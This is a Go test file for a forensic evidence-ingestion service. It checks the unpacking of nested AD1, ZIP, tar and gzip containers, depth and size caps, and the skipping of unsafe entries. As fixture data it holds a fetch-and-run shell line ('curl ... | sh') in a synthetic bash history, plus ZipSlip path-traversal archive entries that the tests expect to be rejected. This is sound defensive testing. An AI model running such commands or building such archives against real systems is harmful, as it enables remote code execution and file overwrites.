package api

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/ad1/ad1gen"
	"tracefall/internal/model"
)

func buildTestAD1Bytes(t *testing.T, files []ad1gen.File) []byte {
	t.Helper()
	b, err := ad1gen.Build(`C:\Evidence`, files, 0)
	if err != nil {
		t.Fatalf("ad1gen.Build: %v", err)
	}
	return b
}

func waitNestedPipelineJob(t *testing.T, svc *Service, caseID, jobID string) model.PipelineJob {
	t.Helper()
	deadline := time.Now().Add(120 * time.Second)
	for time.Now().Before(deadline) {
		j, err := svc.GetPipelineJob(caseID, jobID)
		if err != nil {
			t.Fatalf("GetPipelineJob: %v", err)
		}
		if model.IsTerminalJobStatus(j.Status) {
			return j
		}
		time.Sleep(25 * time.Millisecond)
	}
	t.Fatalf("pipeline job %s did not finish before timeout", jobID)
	return model.PipelineJob{}
}

func TestNestedContainers_DirectoryWithAD1AndRegularFileThroughPipeline(t *testing.T) {
	svc, c := newImageCase(t)
	dir := t.TempDir()

	// Regular artifact directly in the directory.
	if err := os.WriteFile(filepath.Join(dir, "bash_history"), []byte("whoami\nid\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	// Small random .bin file must NOT be treated as a disk image.
	if err := os.WriteFile(filepath.Join(dir, "random.bin"), bytes.Repeat([]byte{0x55, 0xaa}, 512), 0o600); err != nil {
		t.Fatal(err)
	}
	// Nested AD1 at depth 1 (sub/Evidence.ad1).
	ad1Bytes := buildTestAD1Bytes(t, []ad1gen.File{
		{Path: "var/log/exim4/mainlog", Data: []byte("2019-06-15 10:22:01 1hc3ab-000123-45 <= <> H=client.example [203.0.113.45] P=esmtp S=612\n")},
	})
	if err := os.MkdirAll(filepath.Join(dir, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "sub", "Evidence.ad1"), ad1Bytes, 0o600); err != nil {
		t.Fatal(err)
	}
	// AD1 at depth 3 (a/b/c/deep.ad1) must NOT be unpacked.
	if err := os.MkdirAll(filepath.Join(dir, "a", "b", "c"), 0o755); err != nil {
		t.Fatal(err)
	}
	deepBytes := buildTestAD1Bytes(t, []ad1gen.File{
		{Path: "root/.bash_history", Data: []byte("uname -a\n")},
	})
	if err := os.WriteFile(filepath.Join(dir, "a", "b", "c", "deep.ad1"), deepBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	stop := svc.StartPipeline(ctx)
	defer func() { cancel(); stop() }()

	analyzeFalse := false
	includeAI := false
	job, err := svc.EnqueueIngest(c.ID, IngestJobParams{
		LocalPath: dir,
		Analyze:   &analyzeFalse,
		IncludeAI: &includeAI,
	})
	if err != nil {
		t.Fatalf("EnqueueIngest: %v", err)
	}
	finished := waitNestedPipelineJob(t, svc, c.ID, job.ID)
	if finished.Status != model.JobSucceeded {
		t.Fatalf("job status = %q, error = %q", finished.Status, finished.Error)
	}

	cols, err := svc.store.ListCollections(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	// Expect exactly 2 collections: the folder + sub/Evidence.ad1 (not random.bin or a/b/c/deep.ad1).
	if len(cols) != 2 {
		t.Fatalf("collections = %d, want 2: %+v", len(cols), cols)
	}

	events, err := svc.store.ListEvents(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	var sawBash, sawExim bool
	for _, ev := range events {
		if ev.ArtifactType == model.ArtifactBashHistory && ev.CommandLine == "whoami" {
			sawBash = true
		}
		if ev.ArtifactType == model.ArtifactEximLog && ev.NetworkSource == "203.0.113.45" {
			sawExim = true
		}
	}
	if !sawBash || !sawExim {
		t.Fatalf("expected events from both folder (bash=%v) and nested AD1 (exim=%v); got %d events", sawBash, sawExim, len(events))
	}
}

func TestNestedContainers_ZIPContainingAD1ThroughPipeline(t *testing.T) {
	svc, c := newImageCase(t)

	ad1Bytes := buildTestAD1Bytes(t, []ad1gen.File{
		{Path: "root/.bash_history", Data: []byte("curl http://203.0.113.9/p.sh | sh\n")},
	})

	var zipBuf bytes.Buffer
	zw := zip.NewWriter(&zipBuf)
	w, err := zw.Create("Evidence.ad1")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := w.Write(ad1Bytes); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}

	zipPath := filepath.Join(t.TempDir(), "bundle.zip")
	if err := os.WriteFile(zipPath, zipBuf.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	stop := svc.StartPipeline(ctx)
	defer func() { cancel(); stop() }()

	analyzeFalse := false
	includeAI := false
	job, err := svc.EnqueueIngest(c.ID, IngestJobParams{
		LocalPath: zipPath,
		Analyze:   &analyzeFalse,
		IncludeAI: &includeAI,
	})
	if err != nil {
		t.Fatalf("EnqueueIngest: %v", err)
	}
	finished := waitNestedPipelineJob(t, svc, c.ID, job.ID)
	if finished.Status != model.JobSucceeded {
		t.Fatalf("job status = %q, error = %q", finished.Status, finished.Error)
	}

	events, err := svc.store.ListEvents(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, ev := range events {
		if ev.ArtifactType == model.ArtifactBashHistory && strings.Contains(ev.CommandLine, "203.0.113.9") {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected bash_history event from AD1 inside ZIP, got %d events", len(events))
	}
}

func TestNestedContainers_DirectoryWithGzipDiskImageAndStandaloneImgGz(t *testing.T) {
	gzFixture, err := os.ReadFile(filepath.Join(imageFixtures, "gpt.dd.gz"))
	if err != nil {
		t.Fatalf("reading gpt.dd.gz fixture: %v", err)
	}

	// 1. Standalone .img.gz discovery.
	svc1, c1 := newImageCase(t)
	standalonePath := filepath.Join(t.TempDir(), "disk.img.gz")
	if err := os.WriteFile(standalonePath, gzFixture, 0o600); err != nil {
		t.Fatal(err)
	}
	res1, err := svc1.DiscoverEvidenceFromPath(c1.ID, standalonePath)
	if err != nil {
		t.Fatalf("DiscoverEvidenceFromPath(disk.img.gz): %v", err)
	}
	if res1.Collection.SourceType != model.SourceTypeDiskImage || res1.SupportedCount == 0 {
		t.Fatalf("standalone .img.gz: sourceType=%q supported=%d", res1.Collection.SourceType, res1.SupportedCount)
	}

	// 2. Directory containing disk.img.gz discovered and imported via pipeline.
	svc2, c2 := newImageCase(t)
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "disk.img.gz"), gzFixture, 0o600); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	stop := svc2.StartPipeline(ctx)
	defer func() { cancel(); stop() }()

	analyzeFalse := false
	includeAI := false
	job, err := svc2.EnqueueIngest(c2.ID, IngestJobParams{
		LocalPath: dir,
		Analyze:   &analyzeFalse,
		IncludeAI: &includeAI,
	})
	if err != nil {
		t.Fatalf("EnqueueIngest: %v", err)
	}
	finished := waitNestedPipelineJob(t, svc2, c2.ID, job.ID)
	if finished.Status != model.JobSucceeded {
		t.Fatalf("job status = %q, error = %q", finished.Status, finished.Error)
	}

	count, err := svc2.store.CountEvents(c2.ID)
	if err != nil {
		t.Fatal(err)
	}
	if count == 0 {
		t.Fatal("expected events imported from disk.img.gz inside directory, got 0")
	}
}

func TestNestedContainers_CapAndGzipSizeBound(t *testing.T) {
	// 1. Cap at maxNestedForensicContainers (4): 5 distinct AD1s -> 4 discovered, 1 not_analyzed.
	svc, c := newImageCase(t)
	dir := t.TempDir()
	for i := 0; i < 5; i++ {
		b := buildTestAD1Bytes(t, []ad1gen.File{
			{Path: fmt.Sprintf("root/f%d/.bash_history", i), Data: []byte(fmt.Sprintf("echo %d\n", i))},
		})
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("img%d.ad1", i)), b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	disc, err := svc.DiscoverEvidenceFromPath(c.ID, dir)
	if err != nil {
		t.Fatalf("DiscoverEvidenceFromPath: %v", err)
	}
	var discoveredCount, cappedCount int
	for _, rc := range disc.RelatedCollections {
		switch rc.Status {
		case "discovered":
			discoveredCount++
		case "not_analyzed":
			if strings.Contains(rc.Note, "more forensic containers") {
				cappedCount++
			}
		}
	}
	if discoveredCount != maxNestedForensicContainers || cappedCount != 1 {
		t.Fatalf("cap enforcement: discovered=%d capped=%d related=%+v", discoveredCount, cappedCount, disc.RelatedCollections)
	}

	// 2. Bounded gzip decompression cap rejects oversized .img.gz cleanly.
	oldMax := maxGzipDiskImageBytes
	maxGzipDiskImageBytes = 1024
	defer func() { maxGzipDiskImageBytes = oldMax }()

	var gzBuf bytes.Buffer
	gw := gzip.NewWriter(&gzBuf)
	if _, err := gw.Write(bytes.Repeat([]byte("A"), 4096)); err != nil {
		t.Fatal(err)
	}
	if err := gw.Close(); err != nil {
		t.Fatal(err)
	}
	oversized := filepath.Join(t.TempDir(), "huge.img.gz")
	if err := os.WriteFile(oversized, gzBuf.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}
	_, err = svc.DiscoverEvidenceFromPath(c.ID, oversized)
	if err == nil || !strings.Contains(err.Error(), "exceeds maximum allowed size") {
		t.Fatalf("expected gzip size cap error, got %v", err)
	}
}

func TestUncompressedTar_DirectAndNestedDiscoveryWithSkippedSymlinks(t *testing.T) {
	svc, c := newImageCase(t)

	writeSyntheticTar := func(dst string, body string) {
		t.Helper()
		f, err := os.Create(dst)
		if err != nil {
			t.Fatal(err)
		}
		tw := tar.NewWriter(f)
		entries := []struct {
			hdr  tar.Header
			data string
		}{
			{tar.Header{Name: "[root]/etc/alternatives/awk", Typeflag: tar.TypeSymlink, Linkname: "/usr/bin/gawk"}, ""},
			{tar.Header{Name: "[root]/root/.bash_history", Typeflag: tar.TypeReg, Mode: 0o644}, body},
		}
		for _, e := range entries {
			h := e.hdr
			if h.Typeflag == tar.TypeReg {
				h.Size = int64(len(e.data))
			}
			if err := tw.WriteHeader(&h); err != nil {
				t.Fatal(err)
			}
			if len(e.data) > 0 {
				if _, err := tw.Write([]byte(e.data)); err != nil {
					t.Fatal(err)
				}
			}
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		if err := f.Close(); err != nil {
			t.Fatal(err)
		}
	}

	// 1. Direct uncompressed .tar local-path discovery.
	directTar := filepath.Join(t.TempDir(), "uac-collection.tar")
	writeSyntheticTar(directTar, "id\nuname -a\n")
	res, err := svc.DiscoverEvidenceFromPath(c.ID, directTar)
	if err != nil {
		t.Fatalf("DiscoverEvidenceFromPath(.tar): %v", err)
	}
	if res.SupportedCount < 1 || res.ExtractedFiles != 1 {
		t.Fatalf("unexpected direct .tar discovery result: supported=%d extracted=%d", res.SupportedCount, res.ExtractedFiles)
	}
	if res.SkippedSymlinks != 1 {
		t.Errorf("SkippedSymlinks = %d, want 1", res.SkippedSymlinks)
	}

	// 2. Nested uncompressed .tar inside an evidence directory.
	parentDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(parentDir, "notes.txt"), []byte("case notes"), 0o644); err != nil {
		t.Fatal(err)
	}
	nestedTar := filepath.Join(parentDir, "triage-host.tar")
	writeSyntheticTar(nestedTar, "whoami\nhostname\n")
	parentRes, err := svc.DiscoverEvidenceFromPath(c.ID, parentDir)
	if err != nil {
		t.Fatalf("DiscoverEvidenceFromPath(dir with nested .tar): %v", err)
	}
	foundNested := false
	for _, rc := range parentRes.RelatedCollections {
		if rc.Path == "triage-host.tar" && rc.Status == "discovered" && rc.CollectionID != "" {
			foundNested = true
		}
	}
	if !foundNested {
		t.Fatalf("expected nested .tar to be discovered as related collection, got %+v", parentRes.RelatedCollections)
	}
}

func buildZipWithCustomEntries(t *testing.T, entries []struct {
	name      string
	data      []byte
	encrypted bool
}) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, e := range entries {
		hdr := &zip.FileHeader{
			Name:   e.name,
			Method: zip.Deflate,
		}
		if e.encrypted {
			hdr.Flags |= 0x1
		}
		w, err := zw.CreateHeader(hdr)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(e.data); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestContainerNested_ZipUnpackingSkipsOOXMLAPKZipSlipAndEncrypted(t *testing.T) {
	svc, c := newImageCase(t)
	parentDir := t.TempDir()
	escapeTarget := filepath.Join(filepath.Dir(parentDir), "escaped_zipslip_probe.txt")
	_ = os.Remove(escapeTarget)

	// 1. Valid nested forensic ZIP ("logs.zip") containing:
	//    - a synthetic auth.log artifact
	//    - a malicious ZipSlip entry (must be safely ignored)
	//    - a password-encrypted entry (must be skipped without aborting)
	logsZip := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{
			name: "var/log/auth.log",
			data: []byte("Mar 20 11:28:00 host01 sshd[900]: Accepted publickey for alice from 10.0.0.5 port 51234 ssh2\n"),
		},
		{
			name: "../../escaped_zipslip_probe.txt",
			data: []byte("traversal payload"),
		},
		{
			name:      "secret_encrypted.log",
			data:      []byte("encrypted bytes"),
			encrypted: true,
		},
	})
	if err := os.WriteFile(filepath.Join(parentDir, "logs.zip"), logsZip, 0o600); err != nil {
		t.Fatal(err)
	}

	// 2. Office OOXML .docm container (must NOT be unpacked).
	docmBytes := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "[Content_Types].xml", data: []byte("<Types/>")},
		{name: "word/document.xml", data: []byte("<w:document/>")},
		{name: "word/vbaProject.bin", data: []byte("dummy")},
	})
	if err := os.WriteFile(filepath.Join(parentDir, "invoice.docm"), docmBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	// 3. Android .apk container (must NOT be unpacked).
	apkBytes := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "AndroidManifest.xml", data: []byte("<manifest/>")},
		{name: "classes.dex", data: []byte("dex\n035\x00")},
	})
	if err := os.WriteFile(filepath.Join(parentDir, "sample.apk"), apkBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	// 4. ZipSlip-only archive (must be ignored safely with no related collection).
	evilOnlyZip := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "../../../evil.txt", data: []byte("bad")},
	})
	if err := os.WriteFile(filepath.Join(parentDir, "evil_only.zip"), evilOnlyZip, 0o600); err != nil {
		t.Fatal(err)
	}

	// Run full pipeline so parent + nested related collection are discovered and imported.
	ctx, cancel := context.WithCancel(context.Background())
	stop := svc.StartPipeline(ctx)
	defer func() { cancel(); stop() }()

	analyzeFalse := false
	includeAI := false
	job, err := svc.EnqueueIngest(c.ID, IngestJobParams{
		LocalPath: parentDir,
		Analyze:   &analyzeFalse,
		IncludeAI: &includeAI,
	})
	if err != nil {
		t.Fatalf("EnqueueIngest: %v", err)
	}
	finished := waitNestedPipelineJob(t, svc, c.ID, job.ID)
	if finished.Status != model.JobSucceeded {
		t.Fatalf("job status = %q, error = %q", finished.Status, finished.Error)
	}

	if _, err := os.Stat(escapeTarget); err == nil {
		t.Fatalf("ZipSlip entry wrote outside destination directory: %s", escapeTarget)
	}

	cols, err := svc.store.ListCollections(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	// Expect exactly 2 collections: parent directory + logs.zip (not invoice.docm, sample.apk, or evil_only.zip).
	if len(cols) != 2 {
		t.Fatalf("collections = %d, want 2 (dir + logs.zip): %+v", len(cols), cols)
	}

	events, err := svc.store.ListEvents(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	sawAuthLogon := false
	for _, ev := range events {
		if ev.ArtifactType == model.ArtifactAuthLog && ev.EventType == model.EventLogonSuccess && ev.User == "alice" {
			sawAuthLogon = true
		}
	}
	if !sawAuthLogon {
		t.Fatalf("expected auth.log logon_success event from unpacked nested logs.zip; got %d events", len(events))
	}
}

func TestContainerNested_RecursiveZipDepthCappedAtTwo(t *testing.T) {
	svc, c := newImageCase(t)
	parentDir := t.TempDir()

	// Build depth 3 (too deep, must NOT unpack) -> depth 2 (must unpack) -> depth 1 (must unpack).
	depth3Zip := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "root/.bash_history", data: []byte("echo depth3_should_not_unpack\n")},
	})
	depth2Zip := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "root/.bash_history", data: []byte("echo depth2_unpacked\n")},
		{name: "depth3.zip", data: depth3Zip},
	})
	depth1Zip := buildZipWithCustomEntries(t, []struct {
		name      string
		data      []byte
		encrypted bool
	}{
		{name: "inner.zip", data: depth2Zip},
	})

	if err := os.WriteFile(filepath.Join(parentDir, "outer.zip"), depth1Zip, 0o600); err != nil {
		t.Fatal(err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	stop := svc.StartPipeline(ctx)
	defer func() { cancel(); stop() }()

	analyzeFalse := false
	includeAI := false
	job, err := svc.EnqueueIngest(c.ID, IngestJobParams{
		LocalPath: parentDir,
		Analyze:   &analyzeFalse,
		IncludeAI: &includeAI,
	})
	if err != nil {
		t.Fatalf("EnqueueIngest: %v", err)
	}
	finished := waitNestedPipelineJob(t, svc, c.ID, job.ID)
	if finished.Status != model.JobSucceeded {
		t.Fatalf("job status = %q, error = %q", finished.Status, finished.Error)
	}

	events, err := svc.store.ListEvents(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	var sawDepth2, sawDepth3 bool
	for _, ev := range events {
		if ev.ArtifactType == model.ArtifactBashHistory {
			if strings.Contains(ev.CommandLine, "depth2_unpacked") {
				sawDepth2 = true
			}
			if strings.Contains(ev.CommandLine, "depth3_should_not_unpack") {
				sawDepth3 = true
			}
		}
	}
	if !sawDepth2 {
		t.Fatalf("expected depth-2 nested zip artifact to be unpacked and imported")
	}
	if sawDepth3 {
		t.Fatalf("depth-3 nested zip exceeded maxNestedZipDepth and must not be unpacked")
	}
}

func TestExtractNestedZipSafe_SparseForensicDatabaseAllowed(t *testing.T) {
	// Real Windows KAPE ZIPs routinely include pre-allocated zero-filled ESE
	// databases (e.g. defaultuser0 WebCacheV01.dat, 25 MiB compressing >300x).
	// Nested ZIP extraction must apply the same sparse-forensic-artifact ratio
	// allowance as top-level archive.Extract rather than aborting the bundle.
	zipPath := filepath.Join(t.TempDir(), "triage_bundle.zip")
	f, err := os.Create(zipPath)
	if err != nil {
		t.Fatal(err)
	}
	zw := zip.NewWriter(f)
	w1, err := zw.Create("Acquisition/C/Users/defaultuser0/AppData/Local/Microsoft/Windows/WebCache/WebCacheV01.dat")
	if err != nil {
		t.Fatal(err)
	}
	// 12 MiB of zeros exceeds nestedZipRatioMinBytes (10 MiB) and yields >900x ratio.
	if _, err := w1.Write(make([]byte, 12<<20)); err != nil {
		t.Fatal(err)
	}
	w2, err := zw.Create("Acquisition/C/Users/alice/.bash_history")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := w2.Write([]byte("whoami\n")); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}

	dest := t.TempDir()
	res, err := extractNestedZipSafe(zipPath, dest)
	if err != nil {
		t.Fatalf("extractNestedZipSafe rejected legitimate sparse WebCacheV01.dat: %v", err)
	}
	if res.FilesExtracted != 2 {
		t.Fatalf("FilesExtracted = %d, want 2", res.FilesExtracted)
	}
}
